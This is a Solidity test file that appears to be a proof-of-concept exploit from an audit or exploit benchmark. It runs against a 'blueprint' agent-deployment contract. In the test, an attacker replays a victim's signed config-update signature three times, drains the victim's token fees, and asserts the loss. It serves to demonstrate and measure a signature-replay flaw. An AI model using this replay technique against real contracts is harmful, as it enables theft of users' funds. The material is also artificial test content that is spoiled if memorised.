// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L00_r1 is ExhibitHarness {
    uint256 private constant FEE = 100 ether;
    uint256 private constant REPLAYS = 3;
    string private constant CONFIG = "updated-config";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address bob = address(0xB0B);

        // Admin configures the payment token and update fee.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);

        // Alice funds her account and approves the protocol (normal setup).
        mockToken.mint(alice, 1000 ether);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Alice creates an agent/deployment and a worker picks it up.
        vm.prank(alice);
        blueprint.createAgentWithToken(projectId, "proposal", address(0), "url", address(mockToken));
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(alice);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);

        // Alice signs the config update digest.
        bytes memory sig = _signUpdate(pk, requestID);

        // Register balances before any fee transfers.
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Bob replays Alice's signature repeatedly.
        vm.startPrank(bob);
        for (uint256 i = 0; i < REPLAYS; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, CONFIG, sig
            );
        }
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(afterBal, beforeBal - FEE * REPLAYS, "signature replay did not drain fee");
        assertLt(afterBal, beforeBal, "victim balance did not decrease");
    }

    function _signUpdate(uint256 pk, bytes32) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
